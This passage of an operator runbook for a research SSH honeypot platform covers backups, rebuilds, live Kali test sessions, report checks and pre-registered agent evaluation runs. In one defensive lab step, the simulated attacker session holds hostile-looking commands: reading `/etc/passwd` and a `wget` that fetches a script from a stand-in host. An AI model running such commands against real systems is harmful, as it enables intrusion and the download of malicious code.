     - **41 tracked files leave your checkout** while it is on this branch (the agent-v2 modules and the OT-20 helpers such as `scripts/adaptive_v2/stage4.py`). They come back when you switch back. Your untracked files, `data/` and the evidence under `docs/phases/evidence/` stay.
     - **If OT-20 is still open, finish or pause it first.** To go back: `git switch --detach c96693b` (or the commit step a prints) and repeat step d.
   - **Database:** it is already at schema 4, so ai-core makes **no copy of its own** this time: the copy in step b is the only backup. The new build adds four columns to `reports` (a metadata change, instant on 3377 rows) and, at start, writes the one missing report. Old reports keep their files and become `ready` rows. The copy is made with SQLite's own backup, not `cp`: the database has an unmerged `-wal` file, and a plain copy of the main file would miss what it holds.
   - **Mode:** `ORCHESTRATOR_MODE` and the other `.env` keys are not touched.
4. **Commands:**
   - **a. Where things stand:**
     ```bash
     cd ~/projects/Main-Repo
     DC="sudo docker compose --profile application"
     git log -1 --oneline
     git status --short --untracked-files=no
     $DC ps ai-core
     grep -E '^(ORCHESTRATOR_MODE|ADAPTIVE_[A-Z_]*)=' .env
     ```
   - **b. Stop ai-core, copy the database (SQLite backup, owner-only file) and check the copy:**
     ```bash
     $DC stop ai-core
     (umask 077; python3 -c "import sqlite3,sys; s=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); d=sqlite3.connect(sys.argv[1]); s.backup(d); d.close(); s.close()" data/app/db/platform.sqlite3.bak-phase17-$(date +%Y%m%d))
     ls -l data/app/db/platform.sqlite3.bak-phase17-*
     python3 -c "import sqlite3,sys; c=sqlite3.connect('file:'+sys.argv[1]+'?mode=ro', uri=True); print('integrity', c.execute('pragma integrity_check').fetchone()[0]); print('sessions', c.execute('select count(*) from sessions').fetchone()[0], 'reports', c.execute('select count(*) from reports').fetchone()[0])" data/app/db/platform.sqlite3.bak-phase17-$(date +%Y%m%d)
     ```
   - **c. Check out Phase 17** (your untracked files under `audit/`, `assets/` and `docs/phases/evidence/` stay):
     ```bash
     git switch --detach phase17-reports
     git log -1 --oneline
     git status --short --untracked-files=no
     ```
   - **d. Rebuild and start only ai-core** (not `deploy/build.sh`, which rebuilds every image):
     ```bash
     $DC build ai-core
     $DC up -d --no-deps ai-core
     sleep 40
     $DC ps ai-core
     $DC logs --tail 8 ai-core
     ```
   - **e. Check the migration** (one line, then the backups):
     ```bash
     python3 -c "import sqlite3; c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); print('schema', c.execute(\"select value from meta where key='schema_version'\").fetchone()[0]); print([r[1] for r in c.execute('pragma table_info(reports)')]); print(c.execute('select status, count(*) from reports group by 1').fetchall())"
     ls data/app/db | grep bak
     ```
5. **Expected:**
   - **a:** the `c96693b` commit line (your way back); `git status` prints nothing; `ps` shows ai-core (it may already be stopped); the `grep` prints the four lines listed above.
   - **b:** the `ls` shows a file of about 183 MB with `-rw-------`; the check prints `integrity ok` and `sessions 3378 reports 3377` (the numbers may be higher if sessions ended since).
   - **c:** `git log` shows the commit Claude named (the tip of `phase17-reports`); `git status` prints nothing.
   - **d:** `build` ends with `Image ... Built`; `ps` shows `ai-core` `Up` (ai-core has no health check, so there is no `healthy`); the log shows `adaptive_agent ADAPTIVE_CONFIG_unusable: ...; running as shadow` (expected, see above) and `ai-core service started mode=shadow requested=shadow`, and no `Traceback`.
   - **e:** `schema 4`; the column list ends with `status`, `error`, `attempts`, `generated_at`; the status line is `[('ready', 3377)]` or `[('ready', 3378)]` (the missing report is written at start); the `ls` shows your new copy and the older ones.
6. **Verify:** `$DC ps ai-core` says `Up` and the step e line shows `schema 4`.
7. **Send back:** the step a lines (commit, `ps`, the four `.env` lines), the step b `ls` and check lines, the step c commit line, the step d `ps` line and log lines, and the step e output.

---

## OT-29 — Phase 17: one normal and one contained live Kali session, with the dashboard stopped

1. **Why:** AC17-1 (a closed live session produces both files without the dashboard), AC17-3 and AC17-4 (the PDF opens in a standard parser and agrees with the database and the STIX bundle), AC17-5 to AC17-7 (lifecycle, final block and disconnect statuses, downloads) can only be shown on live sessions. The verdict of Phase 17 stays BLOCKED until this passes.
2. **What:** stop the dashboard so nothing depends on it, run a normal Kali session and a contained one, run the checker for each, open both PDFs on screen and in print preview, compare them with the database, restart the dashboard and download both reports through it.
3. **Where:** the Ubuntu VM (`~/projects/Main-Repo`) and Kali. **Prerequisite:** OT-28 done, ai-core `Up`. Use the honeypot test user from `data/cowrie/etc/userdb.txt`; type it yourself and never paste it into the chat. Run `sudo -v` before every Phase 14 step, as in OT-10.
   - **Mode:** any mode works (`shadow` shows decisions without deception events; `act-frozen` or `act-learn` also shows profile events). Say which one you used.
   - **Helpers:** `scripts/phase17/lab_checks.py` reads the database and the guard store read-only and prints no password. The contained session reuses the Phase 14 helper (OT-10): its steps rewrite `docs/phases/evidence/phase14_lab.json` in this checkout, which step f restores.
4. **Commands:**
   - **a. Pick up the wording fix** (one commit after OT-28: a decision that was never submitted now shows its target profile as "not recorded" instead of "none"). The main checkout is on `1d0af98`; this moves it to the branch tip Claude names and rebuilds ai-core. No backup is needed (nothing in the database changes):
     ```bash
     cd ~/projects/Main-Repo
     DC="sudo docker compose --profile application"
     git switch --detach phase17-reports
     git log -1 --oneline
     ```
     ```bash
     $DC build ai-core
     $DC up -d --no-deps ai-core
     ```
   - **b. Check that the lab is clean** (the Phase 14 `setup` needs all five services running, so this comes **before** the dashboard is stopped; it also puts the guard in `detect` and checks that nothing is blocked):
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py setup
     ```
   - **c. Stop the dashboard:**
     ```bash
     $DC stop dashboard
     $DC ps dashboard
     ```
   - **d. The normal session.** On Kali, log in, type these lines a few seconds apart, then `exit`:
     ```bash
     ssh -p 2222 <user>@10.77.10.10
     ```
     ```
     uname -a
     cat /etc/passwd
     ls /tmp
     wget http://198.51.100.7/x.sh
     exit
     ```
     On the VM, wait 40 seconds (no further Kali activity is needed), then:
     ```bash
     .venv/bin/python scripts/phase17/lab_checks.py list
     ```
     ```bash
     .venv/bin/python scripts/phase17/lab_checks.py check --session <the newest closed session id> --label normal --evidence
     ```
   - **e. The contained session** (the Phase 14 steps; the Kali commands are the ones the helper prints, as in OT-10: the port-forward trigger, then the reconnect test, which must time out). **Run nothing on Kali until the helper has printed `On Kali, run the trigger`**: the helper takes its starting point just before that line, and a trigger run earlier makes it wait for a second record and print `FAIL ... got None`. That is the most likely reason for the `FAIL` of the 2026-12-04 run, where the guard had in fact acted and recorded a verified containment:
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py l14-3
     ```
     Wait 40 seconds after `l14-3` ends, then:
     ```bash
     .venv/bin/python scripts/phase17/lab_checks.py list
     ```
     ```bash
     .venv/bin/python scripts/phase17/lab_checks.py check --session <the session id of the trigger> --label contained --evidence
     ```
     ```bash
     sudo -v && .venv/bin/python scripts/phase14/lab_checks.py finish
     ```
   - **f. Restore the Phase 14 evidence file** (`setup`, `l14-3` and `finish` rewrote it):
     ```bash
     git checkout -- docs/phases/evidence/phase14_lab.json
     git status --short --untracked-files=no
     ```
   - **g. Look at the PDFs.** `check` printed each PDF path. Open both in the document viewer (`xdg-open <path>`), and:
     - on screen: read every page; look for clipped or overlapping text, a missing section, a table that runs off the page, unreadable headings;
     - print preview: open File > Print in the viewer, choose black and white (or grayscale) if offered, and look at the preview of the first page, a table page and a figure page; do not print.
     - compare with the database: the `Database against PDF` table printed by `check` lists the fields; for one session also check by eye that the command list in the PDF is the list you typed.
   - **h. Record your confirmations** (only for what you did):
     ```bash
     .venv/bin/python scripts/phase17/lab_checks.py confirm --dashboard-stopped --pdf-screen --pdf-print-preview
     ```
   - **i. Restart the dashboard and download both reports through it** (as in OT-23):
     ```bash
     $DC up -d --no-deps dashboard
     ```
     Open **Reports**, pick the session, click **Download STIX 2.1 bundle** and **Download PDF report**, then:
     ```bash
     cd ~/Downloads
     sha256sum <REPORT_ID>.pdf <REPORT_ID>.stix.json
     cd ~/projects/Main-Repo
     .venv/bin/python scripts/phase17/lab_checks.py finish
     ```
5. **Expected:**
   - **a:** the commit line is the one Claude named; `build` ends with `Image ... Built`.
   - **b:** the helper ends with `PASS` (services running, guard in `detect`, nothing blocked).
   - **c:** the dashboard container is `Exited`.
   - **d and e:** `list` shows the new session as `closed ... report: ready` within about 40 seconds of its end (a contained session can take up to 5 minutes if the guard is slow; `report: pending` means the report is waiting for the guard, not lost).
   - **`check`:** seven `PASS` lines (`L17-1` to `L17-7`), then the `Database against PDF` table with every line `ok`, and `recorded in docs/phases/evidence/phase17_lab.json`.
   - **contained session:** the PDF's containment section (section 5 when the session has no agent decision, section 6 when it has) shows `Block status` and `Disconnect status` as two separate rows with the values the guard recorded; for a verified containment both read `verified`.
   - **f:** `git status` prints one line, ` M docs/phases/evidence/phase17_lab.json` (the evidence the two `check` runs wrote); nothing about `phase14_lab.json`.
   - **i:** the two `sha256sum` values equal the PDF SHA-256 and STIX SHA-256 rows the Reports page shows; the last command prints `ALL LIVE CHECKS PASS`.
6. **Verify:** the last command's `ALL LIVE CHECKS PASS`, and your own answer to the on-screen and print-preview questions in step g.
7. **Send back:** both `check` outputs (the PDF path lines may stay), the `finish` line, the two hash lines, the mode you used, and for each PDF one line: readable on screen yes or no, print preview fine yes or no, and a description of anything clipped, overlapping or confusing. Do not send the PDFs unless Claude asks; they contain commands you typed.

**Run notes (owner, 2026-12-04, build `e024046`, agent mode `shadow`; recorded as D-376).** Steps a to d, f (apart from the expected-output line corrected above), h and i matched. Both sessions passed `L17-1` to `L17-7` with the dashboard stopped, the reports were `ready` about 17 s after each session closed, the contained report showed `verified` for block and disconnect as two rows, the dashboard download hashes equalled the Reports page, and `finish` printed `ALL LIVE CHECKS PASS`. Two things differed: `l14-3` printed `FAIL: expected a verified enforce record, got None` although the guard store holds the final record and Kali was blocked (see step e), and the PDF named for the normal session in step g was an older one-page report of another session, which is why OT-29b exists. Claude then ran the official STIX validator on copies of both live bundles: both pass.

## OT-29b — Phase 17: open the normal session's own report on screen and in print preview

1. **Why:** the verdict of Phase 17 stays BLOCKED until a person has looked at both live reports. In OT-29 step g the file named for the normal session was `reports/generated/0010ce1b-94a8-577d-b370-36088d5f285b.pdf` (1 page), a report written on 2026-11-24 for another session, before Phase 17. The report Phase 17 wrote for the normal session is `d01e1340-4332-5f56-99d1-2c62fce15e1e.pdf` (8 pages). The `confirm` flags cannot tell which file was opened. The print preview is the one thing Claude cannot check (whether the ivory page tint prints as a near-white page).
2. **What:** open that one file on screen, read it, and look at its print preview.
3. **Where:** the Ubuntu VM, `~/projects/Main-Repo/reports/generated/`. **Prerequisite:** OT-29 done. Nothing else changes: no rebuild, no Kali, no sudo.
4. **Commands:**
   ```bash
   cd ~/projects/Main-Repo/reports/generated
   pdfinfo d01e1340-4332-5f56-99d1-2c62fce15e1e.pdf | grep -E "Title|Pages"
   ```
   ```bash
   xdg-open d01e1340-4332-5f56-99d1-2c62fce15e1e.pdf
   ```
   In the viewer: read all 8 pages; then File > Print, choose black and white (or grayscale) if offered, and look at the preview of page 1, page 5 (a table page) and page 6 (the figure). Do not print.
5. **Expected:** `Title:` reads `CDP session incident report 13f17d6b8367` and `Pages:` reads `8`. Page 1 is the title page with the contents list; pages 2 to 8 hold sections 1 to 7 (Incident Summary to Limitations). Page 6 shows the decisions table (six rows), a band reading "no profile change recorded" and a row of six hollow circles (the figure). Two cosmetic flaws are known and are in this file because it was written before they were fixed: `decision_id=None` in the last table of page 7, and the note under the controller-results table starting at the foot of page 6 and ending on page 7. The preview in black and white should show near-white pages with dark text.
6. **Verify:** the title and page count above, and your own answers to the on-screen and print-preview questions.
7. **Send back:** one line: readable on screen yes or no, print preview fine yes or no, and a description of anything clipped, overlapping or confusing other than the two known flaws. Claude records your answer in the evidence file and then decides the verdict.

**Result (owner, 2026-12-05; recorded as D-377):** `OT-29b visual inspection completed. Readable on screen: yes. Print preview fine: yes. Anything clipped or confusing: no.` The reply names only `d01e1340-4332-5f56-99d1-2c62fce15e1e.pdf` and does not echo the `pdfinfo` lines. The question about step e (whether the Kali trigger was run before the helper's prompt) was not answered.

## OT-30 — Agent v2: commit your dashboard edits, rebuild ai-core from `integration-v2-reports` and check v2 shadow with the Phase 17 reports (DONE 2026-12-07)

**Status: done (2026-12-07).** Every step matched. Results are in `PHASE11_V3_REPORT.md` (OT-30, D-346). Your checkout is detached on `2f719b3`, and your dashboard edits are on `owner-dashboard-20261207`.

1. **Why:** the lab runs the Phase 17 build (OT-28), which does not contain agent v2. Every later agent-v2 stage (A/A,
   pilot, live arms, confirmation) needs an ai-core that has both. `integration-v2-reports` (D-345) is
   `phase17-reports` with `mc-agent-v2` merged: schema 5, both test suites green. This rebuild returns the lab to agent
   v2 in **shadow** on the untrained warm-start table, using the `.env` lines that are still there from OT-20. The
   Phase 17 reports keep working.
2. **What:**
   - commit today's dashboard edits on a branch of your own;
   - set aside the Stage 4 evidence copies (identical to the committed ones);
   - stop ai-core and back up the database;
   - check out the integration branch;
   - rebuild only ai-core and check the migration to schema 5;
   - run one pre-flight, one Kali session in shadow, and a check that its Phase 17 report was written.

   Nothing trains a table, nothing switches to an act mode, and the dashboard, controller, guard and Cowrie images are
   not rebuilt.
3. **Where:** the Ubuntu VM, `~/projects/Main-Repo`, and Kali for one session.
   - **Tested:** Claude ran steps a, b and d on a throwaway worktree set up like your checkout: detached at `e024046`,
     the same six modified files, the two untracked fonts and the Stage 4 evidence copies. Step d's switch succeeds and
     the way back works. The Docker steps follow OT-28, which you ran on 2026-12-04; they were not run by Claude (they
     need sudo).
   - **Database:** at the start, ai-core migrates the database from schema 4 to 5. It changes nothing but the version
     label (D-345), and ai-core copies the database first (`…bak-schema4-<UTC>`). Your own copy in step c is the
     reference. The copy is made with SQLite's backup, as in OT-28, because of the `-wal` file.
4. **Commands** (stop at the first unexpected output and send it):
   - **a. Commit your dashboard edits on your own branch.** Add the two font files only if they belong to these edits:
     ```bash
     cd ~/projects/Main-Repo
     git status --short | grep -v '^??' 
     git switch -c owner-dashboard-20261207
     git add dashboard/static/dashboard.css dashboard/templates/_macros.html dashboard/templates/base.html dashboard/templates/reports.html dashboard/templates/sessions.html docs/phases/evidence/phase17_lab.json
     git add dashboard/static/fonts/SourceSerif4-Italic-VariableFont_opsz,wght.ttf dashboard/static/fonts/SourceSerif4-Variable.ttf
     git commit -m "Owner: dashboard edits of 2026-12-07 and phase17_lab.json as in the working tree"
     git log -1 --oneline
     ```
   - **b. Set the Stage 4 evidence copies aside.** They are byte-identical to the ones committed on the integration
     branch, which brings them back in step d:
     ```bash
     mkdir -p ~/cdp-backup/stage4-evidence
     mv docs/phases/evidence/mc_v2_stage4 docs/phases/evidence/mc_v2_stage4_lab.json ~/cdp-backup/stage4-evidence/
     ```
   - **c. Stop ai-core and copy the database** (as OT-28 b):
     ```bash
     DC="sudo docker compose --profile application"
     $DC stop ai-core
     (umask 077; python3 -c "import sqlite3,sys; s=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); d=sqlite3.connect(sys.argv[1]); s.backup(d); d.close(); s.close()" data/app/db/platform.sqlite3.bak-v2int-$(date +%Y%m%d))
     python3 -c "import sqlite3,sys; c=sqlite3.connect('file:'+sys.argv[1]+'?mode=ro', uri=True); print('integrity', c.execute('pragma integrity_check').fetchone()[0]); print('schema', c.execute(\"select value from meta where key='schema_version'\").fetchone()[0])" data/app/db/platform.sqlite3.bak-v2int-$(date +%Y%m%d)
     ```
   - **d. Check out the integration branch:**
     ```bash
     git status --short --untracked-files=no
     git switch --detach integration-v2-reports
     git log -1 --oneline
     ls docs/phases/evidence/mc_v2_stage4 | wc -l
     grep -E '^(ORCHESTRATOR_MODE|ADAPTIVE_[A-Z_]*)=' .env
     ```
   - **e. Rebuild and start only ai-core, then check the migration:**
     ```bash
     $DC build ai-core
     $DC up -d --no-deps ai-core
     sleep 40
     $DC ps ai-core
     $DC logs --tail 12 ai-core
     python3 -c "import sqlite3; c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); print('schema', c.execute(\"select value from meta where key='schema_version'\").fetchone()[0]); print(c.execute('select status, count(*) from reports group by 1').fetchall())"
     ls data/app/db | grep bak-schema4
     ```
   - **f. Pre-flight, health and one shadow session:**
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage rebuild-shadow --expect-mode shadow --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     .venv/bin/python scripts/phase15v2/lab_checks.py health --evidence docs/phases/evidence/mc_v2_rebuild_lab.json
     ```
     Run the Kali session of OT-20 (log in, the six lines, `exit`), wait 30 seconds, then:
     ```bash
     .venv/bin/python scripts/phase15v2/lab_checks.py shadow --last-session --evidence docs/phases/evidence/mc_v2_rebuild_lab.json
     python3 -c "import sqlite3; c=sqlite3.connect('file:data/app/db/platform.sqlite3?mode=ro', uri=True); s=c.execute('select session_id from adaptive_decisions order by decided_at desc limit 1').fetchone()[0]; print(s, c.execute('select status, attempts from reports where session_id=?', (s,)).fetchall())"
     sha256sum data/app/state/adaptive/v2/qtable.json
     ```
5. **Expected:**
   - **a:** the `git status` lists the six modified files. The commit prints one line on `owner-dashboard-20261207`.
   - **c:** `integrity ok`, `schema 4`.
   - **d:** `git status` prints nothing, `git log` shows the tip of `integration-v2-reports` that Claude names in chat (the guide's own commit, `OT-30: …`, or later), `ls` prints `12`, and the
     `.env` lines are `ORCHESTRATOR_MODE=shadow`, `ADAPTIVE_AGENT=v2`, `ADAPTIVE_QTABLE=/app/state/adaptive/v2/qtable.json`
     and `ADAPTIVE_CONFIG=/app/state/adaptive/v2/config.json`.
   - **e:**
     - `build` ends with `Built` and `ps` shows ai-core `Up`;
     - the log shows `adaptive_agent v2 recovery {… 'mode_changed': 0}` and
       `ai-core service started mode=shadow requested=shadow policy=agent reports=True`, and no `Traceback`;
     - then `schema 5`, every report `ready`, and one `platform.sqlite3.bak-schema4-<UTC>` file.
   - **f:**
     - the pre-flight prints six `ok` lines and `PASS`, with the agent `cdp-adaptive-agent-v2` in shadow on
       `ec736076…`;
     - `health` and `shadow` end with `PASS`;
     - the last session's report is `ready`;
     - `sha256sum` prints `ec736076…`: shadow never writes the table.
6. **Verify:**
   ```bash
   ls docs/phases/evidence/mc_v2_stage4/ | tail -1
   python3 -c "import json; d=json.load(open('docs/phases/evidence/mc_v2_rebuild_lab.json')); [print(k, v['pass']) for k, v in sorted(d['checks'].items())]"
   ```
   The first command shows the `rebuild-shadow` pre-flight. The second prints L15-1 and L15-2 as `True`.
7. **Send back:**
   - the outputs of steps a, c, d and e;
   - the last line of every helper run (the whole output of any `FAIL`);
   - the Kali transcript and the report line;
   - the verify output.

   **Way back to the Phase 17 build:** run `git switch owner-dashboard-20261207` (your edits come back), then
   `$DC build ai-core` and `$DC up -d --no-deps ai-core`. The Phase 17 build accepts a schema-5 database: its
   migration only adds what is missing and never lowers the version. Your evidence copies stay in
   `~/cdp-backup/stage4-evidence/` until you delete them.

## OT-31 — Agent v2, Stage 5: A/A, pilot and the pinned sample size (DONE 2026-12-10)

**Status: done (2026-12-10).** Every run and check passed. Results are in `PHASE11_V3_REPORT.md` (Stage 5, D-348).

1. **Why:** the live confirmation (Revision 3 §4.5, stage 7) runs at a sample size computed by a pinned script from a
   pilot, with its margin fixed beforehand (pre-registration §2, §3 E1–E2). Stage 5 produces three things:
   - **5a, A/A:** `cdp-rule-v2` run twice on the same 100 personas, hours apart. It measures live noise and drift. If
     the runs drift, the confirmation interleaves its arms.
   - **5b, pilot:** the frozen candidate and `cdp-rule-v2` on the same 200 personas. It measures the paired spread.
     Its mean difference is **sealed** and is opened only after the confirmation.
   - **5c, the pinned n:** computed from the pilot, written and pinned before any confirmation seed (held-out
     6000–7999) is touched.

   Nothing here learns. Every arm is act-frozen on the pinned warm-start table (`ec736076…`); the baseline arms only
   change `ADAPTIVE_POLICY`.
2. **What:**
   - **You:**
     - switch ai-core to each arm with one helper command;
     - run a pre-flight before each run;
     - capture the egress counters before and after each run;
     - give Claude a go-ahead for each run.
   - **Claude:**
     - pins the Stage 5 tool before the first run;
     - runs each persona run on the VM after your go-ahead, as in 13C (D-322);
     - runs the safety checks and the analyses.
   - **Runs** (persona seeds as pre-registered, §5):

     | Run | Arm | Seeds | Sessions | Time |
     |---|---|---|---|---|
     | `aa-1` | rule-v2 | held-out 5000–5099 | 100 | about 15 min |
     | `aa-2` | rule-v2 | the same 100, at least 2 hours later | 100 | about 15 min |
     | `pilot-candidate` | agent | held-out 5200–5399 | 200 | about 30 min |
     | `pilot-expert` | rule-v2 | the same 200 | 200 | about 30 min |
   - **Defaults, unless you say otherwise before the first run:**
     - guard mode stays `detect` (as in Stage 4);
     - the pilot runs its arms one after the other, candidate first.
3. **Where:** the Ubuntu VM, `~/projects/Main-Repo`. No Kali sessions are needed.
   - **No rebuild:** the running ai-core (`2f719b3`) already has the same code as the new tip. Only scripts and
     documents were added since.
   - **Tested:** Claude ran step a's git commands on a throwaway worktree set up like your checkout, and the tool's
     unit tests (19, with a fake host for the switch). The switch helper writes `.env` (mode 600) and recreates
     ai-core the same way OT-30 did; Claude did not run it against the lab, because it needs sudo.
4. **Commands** (stop at any `MISMATCH`, `FAIL` or unexpected output and send it):
   - **a. Pick up the Stage 5 tools.** Two evidence files in your checkout are now committed, byte-identical, so they
     are set aside first:
     ```bash
     cd ~/projects/Main-Repo
     mkdir -p ~/cdp-backup/ot30-evidence
     mv docs/phases/evidence/mc_v2_rebuild_lab.json docs/phases/evidence/mc_v2_stage4/20261207T162200Z-preflight-rebuild-shadow.json ~/cdp-backup/ot30-evidence/
     git status --short --untracked-files=no
     git switch --detach integration-v2-reports
     git log -1 --oneline
     ```
     Then tell Claude "ready". Claude pins the Stage 5 tool (`addendum-stage5`), commits it, and tells you to
     `git switch --detach integration-v2-reports` once more.
   - **b. A/A run 1:**
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage5.py switch rule-v2
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage aa-1 --expect-mode act-frozen --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     .venv/bin/python scripts/adaptive_v2/stage4.py egress aa-1-before
     ```
     Say "go aa-1". When Claude reports the run finished:
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage4.py egress aa-1-after
     ```
   - **c. A/A run 2, at least 2 hours after run 1 ended.** ai-core may stay on rule-v2 in between. Repeat b with
     `aa-2` in place of `aa-1` in the `--stage` and both `egress` labels, and say "go aa-2".
   - **d. Pilot, candidate arm:**
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage5.py switch agent
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage pilot-candidate --expect-mode act-frozen --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     .venv/bin/python scripts/adaptive_v2/stage4.py egress pilot-candidate-before
     ```
     Say "go pilot-candidate", then `egress pilot-candidate-after` when it ends.
   - **e. Pilot, expert arm:** as d, with `switch rule-v2`, `--stage pilot-expert`, the `pilot-expert-…` labels and
     "go pilot-expert".
   - **f. Back to shadow** after Claude reports the pinned n (step g below):
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage5.py switch shadow
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage stage5-end --expect-mode shadow --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     ```
   - **g. Claude, between your steps** (nothing for you to type):
     - after each run, `stage5.py safety` for that run;
     - after c, `stage5.py aa`: sigma_AA, the drift, and the arm order for the confirmation;
     - after e, `stage5.py pilot` (the mean difference goes to the sealed file only), then `stage5.py n`, which
       writes and pins addendum 3 with n_target and n_run;
     - every result committed on `integration-v2-reports`.
5. **Expected:**
   - **every `switch`:** a status line, then `CHECK: OK`:
     - the arms: `"mode": "act-frozen"`, the requested `policy`, `qtable_loaded_sha256` `ec736076…`, agent
       `cdp-adaptive-agent-v2`;
     - `shadow`: `"mode": "shadow"`.
   - **every pre-flight:** six `ok` lines and `PASS`.
   - **every `egress`:** one file name under `reports/adaptive_v2/egress/`.
   - **Claude's reports:**
     - each run with 100 or 200 sessions, mapped 1:1, `guard_triggers 0`;
     - the safety check `PASS`;
     - after the pilot, n_target and n_run. If n_target exceeds the 1,200 cap, the outcome is "not performed:
       infeasible at the approved margin", and no looser margin is used.
6. **Verify:**
   ```bash
   tail -1 reports/adaptive_v2/stage5-switch-log.jsonl
   ls docs/phases/evidence/mc_v2_stage4/ | tail -3
   ```
   The first shows your last switch with `"check": "OK"`. The second shows the pre-flight you just ran.
7. **Send back:**
   - step a's `git log` line and "ready";
   - after each switch, the last two lines;
   - each pre-flight's last line;
   - each `egress` file name;
   - each go-ahead ("go aa-1", …).

   Claude reads every other file itself.

## OT-32 — Agent v2, Stage 7: the live confirmation, run once (NOW, one arm at a time)

1. **Why:** this is the platform claim of Revision 3. Is the frozen agent-v2 candidate not worse than `cdp-rule-v2` by
   more than 0.3 per session, and better than Random and Static-A? The answer is ACCEPT, REJECT or INCONCLUSIVE.
   - The design is fixed by addendum 3 (D-348): **140 sessions per arm** on held-out positions **6000–6139**, which no
     run has touched. The arms run one after the other, because the A/A found no drift.
   - The analysis is pinned before the first session and runs **once**.
   - The pilot's sealed mean difference is opened only afterwards.
2. **What:** four arms, in this order, each act-frozen on the pinned warm-start table `ec736076…`:
   1. `agent` (the candidate);
   2. `rule-v2`;
   3. `random`;
   4. `static-a`.

   For each arm you do the switch, a pre-flight and the egress captures, and give a go-ahead. Claude runs the 140
   persona sessions (about 45 minutes) and the safety check. After the fourth arm, Claude runs the frozen analysis
   once, then opens the sealed pilot file, and you switch back to shadow. Nothing learns. No Kali sessions are needed.
3. **Where:** the Ubuntu VM, `~/projects/Main-Repo`.
   - No rebuild is needed: no image code has changed.
   - **Tested:** Claude ran step a's git commands on a throwaway worktree set up like your checkout (`f40d1bf` with the
     Stage 5 evidence copies), and 16 unit tests of the analysis. The arm switch is the Stage 5 one you used four
     times.
4. **Commands** (stop at any `MISMATCH`, `FAIL` or unexpected output and send it):
   - **a. Set the Stage 5 evidence copies aside** (all byte-identical to the committed ones) **and pick up the Stage 7
     tool:**
     ```bash
     cd ~/projects/Main-Repo
     mkdir -p ~/cdp-backup/stage5-evidence/mc_v2_stage4
     git ls-files --others --exclude-standard docs/phases/evidence/mc_v2_stage4 | xargs -I{} mv {} ~/cdp-backup/stage5-evidence/mc_v2_stage4/
     mv docs/phases/evidence/mc_v2_aa.json docs/phases/evidence/mc_v2_pilot.json docs/phases/evidence/mc_v2_stage5 ~/cdp-backup/stage5-evidence/
     git status --short --untracked-files=no
     git switch --detach integration-v2-reports
     git log -1 --oneline
     ```
     Then say "ready". Claude pins the Stage 7 tool (`addendum-stage7`), commits it, and tells you to
     `git switch --detach integration-v2-reports` once more.
   - **b. One arm** (`<arm>` is `agent`, then `rule-v2`, then `random`, then `static-a`):
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage5.py switch <arm>
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage confirm-<arm> --expect-mode act-frozen --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     .venv/bin/python scripts/adaptive_v2/stage4.py egress confirm-<arm>-before
     ```
     Say "go confirm-<arm>". When Claude reports the arm finished:
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage4.py egress confirm-<arm>-after
     ```
     If the VM reboots between arms, redo the arm's three commands before its go-ahead.
   - **c. After the fourth arm and Claude's analysis, back to shadow:**
     ```bash
     .venv/bin/python scripts/adaptive_v2/stage5.py switch shadow
     .venv/bin/python scripts/adaptive_v2/stage4.py preflight --stage stage7-end --expect-mode shadow --expect-guard detect --expect-sha ec736076c59fee1470deb47674d095127ab6c3c1732d68490c45a2a781ff865e --signed-by Honeymind
     ```
   - **d. Claude, between your steps:**
     - after each arm, `stage5.py safety` for it, with your two captures;
     - after the fourth, `stage7.py confirm`, which runs once and writes its marker first;
     - then `stage7.py unseal`;
     - everything committed on `integration-v2-reports`.
5. **Expected:**
   - every `switch`: `CHECK: OK` (act-frozen, the arm as `policy`, table `ec736076…`);
   - every pre-flight: six `ok` lines and `PASS`;
   - every `egress`: a file name;
   - each arm: 140 of 140 sessions, mapped 1:1, no guard triggers, safety `PASS`.

   The outcome is whatever the data say. ACCEPT, REJECT and INCONCLUSIVE are all reported as they are. There is no
   rerun, no extension and no looser margin (Revision 3 §4.3).
6. **Verify:**
   ```bash
   tail -1 reports/adaptive_v2/stage5-switch-log.jsonl
   ls docs/phases/evidence/mc_v2_stage4/ | tail -2
   ```
7. **Send back:**
   - step a's `git log` line and "ready";
   - for each arm: the switch's last line, the pre-flight's last line, the two egress file names and the go-ahead.

---

## OT-33 — Dashboard and report redesign: rebuild, look, and tell Claude what you think

1. **Why:** you found the dashboard and the PDF reports hard to use (2026-12-11). The redesign (D-400 to D-403) is built and tested on recorded and fake-API data, but the lab still runs the old images. Your look at the real data decides whether it is accepted; the Phase 16 and Phase 17 verdicts stay BLOCKED until then.
2. **What:**
   - **a.** Rebuild and restart only the dashboard (four screens: Overview, Sessions, Session, Agent, plus How to read this).
   - **b.** Optional, for the new PDF report (`cdp-report-v3`): rebuild and restart only ai-core. On this branch `ai_core/` differs from what OT-30 deployed **only in the report generator**, so nothing else in the live loop changes. AI Core restarts once (a few seconds); the follower resumes from its saved position. Reports already written stay in the old format; new sessions get the new one.
   - **c.** Look at the screens and at one new report, and tell Claude what still feels hard.
